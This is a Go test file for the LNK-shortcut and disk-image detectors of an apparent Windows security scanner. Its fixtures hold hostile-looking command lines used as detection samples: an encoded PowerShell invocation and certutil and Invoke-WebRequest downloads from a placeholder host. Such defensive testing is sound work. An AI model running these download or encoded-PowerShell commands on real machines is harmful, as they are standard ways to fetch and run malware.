package attackvec

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/rayk0l/corvus/internal/core"
)

func TestLnkSuspicious(t *testing.T) {
	bad := []byte("...cmdline: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -enc AAA...")
	if tok, ok := lnkSuspicious(bad); !ok || tok != "PowerShell encoded or retrieval behavior" {
		t.Errorf("expected powershell token, got %q %v", tok, ok)
	}
	clean := []byte("shortcut to C:\\Program Files\\App\\app.exe")
	if _, bad := lnkSuspicious(clean); bad {
		t.Error("benign lnk flagged")
	}
	localCommand := []byte(`C:\Windows\System32\cmd.exe /k C:\Tools\local-tool.cmd`)
	if behavior, bad := lnkSuspicious(localCommand); bad {
		t.Errorf("local cmd shortcut flagged as %q", behavior)
	}
	certutilDownload := []byte(`certutil.exe -urlcache -split -f https://example.invalid/file payload.bin`)
	if behavior, bad := lnkSuspicious(certutilDownload); !bad || behavior != "certutil urlcache" {
		t.Errorf("certutil retrieval combination = %q/%v", behavior, bad)
	}
	powershellDownload := []byte(`powershell.exe -NoProfile Invoke-WebRequest https://example.invalid/file`)
	if _, bad := lnkSuspicious(powershellDownload); !bad {
		t.Error("PowerShell retrieval combination was not detected")
	}
}

func TestScanPreservesCancellation(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	_, err := New().Scan(ctx, &core.Config{})
	if !errors.Is(err, context.Canceled) {
		t.Fatalf("Scan() error=%v want context.Canceled", err)
	}
}

func TestMissingOptionalProfileFoldersDoNotFailScan(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("Windows profile inventory")
	}
	profile := t.TempDir()
	t.Setenv("PUBLIC", filepath.Join(profile, "missing-public"))
	findings, err := New().Scan(context.Background(), &core.Config{UserProfiles: []core.UserProfile{{Path: profile, Accessible: true}}})
	if err != nil || len(findings) != 0 {
		t.Fatalf("optional profile folders absent: findings=%d error=%v", len(findings), err)
	}
}

func TestStagedDiskImageSummaryRemainsSupportingAnomaly(t *testing.T) {
	f := diskImageFinding([]string{`C:\Users\Example\AppData\Local\Temp\delivery.iso`})
	if f.EvidenceClass != "ANOMALY" {
		t.Fatalf("staged disk image class=%s want ANOMALY", f.EvidenceClass)
	}
}

func TestDiskImagesAggregateAsPresenceNotExecution(t *testing.T) {
	f := diskImageFinding([]string{
		`C:\Users\Example\Downloads\one.iso`,
		`C:\Users\Example\Downloads\two.img`,
	})
	if f.EvidenceClass != "CONTEXT" || f.Details["count"] != 2 {
		t.Fatalf("disk image summary=%s count=%v", f.EvidenceClass, f.Details["count"])
	}
	text := strings.ToLower(f.Title + " " + f.Description)
	for _, unsupported := range []string{"mounted", "executed", "payload"} {
		if strings.Contains(text, unsupported) {
			t.Errorf("presence-only summary contains %q claim: %s", unsupported, text)
		}
	}
}

func TestIsStagingPath(t *testing.T) {
	if !isStagingPath(`C:\Users\x\AppData\Local\Temp\a.iso`) {
		t.Error("temp should be staging")
	}
	if isStagingPath(`C:\Users\x\Desktop\a.iso`) {
		t.Error("desktop should not be staging")
	}
}

func TestDocsReasonChmLibrary(t *testing.T) {
	dir := t.TempDir()
	for _, n := range []string{"a.chm", "b.chm", "c.chm"} {
		os.WriteFile(filepath.Join(dir, n), []byte{0x49, 0x54, 0x53, 0x46}, 0o644)
	}
	target := filepath.Join(dir, "d.chm")
	os.WriteFile(target, []byte{}, 0o644)

	reason, docs := docsReason(target)
	if !docs {
		t.Fatalf("CHM-rich dir should count as docs; reason=%q", reason)
	}
}

func TestDocsReasonSiblingExe(t *testing.T) {
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "tool.exe"), []byte("MZ"), 0o644)
	target := filepath.Join(dir, "tool.chm")
	os.WriteFile(target, []byte{}, 0o644)
	if _, docs := docsReason(target); !docs {
		t.Error("stem-matching sibling exe should mark as bundled docs")
	}
}
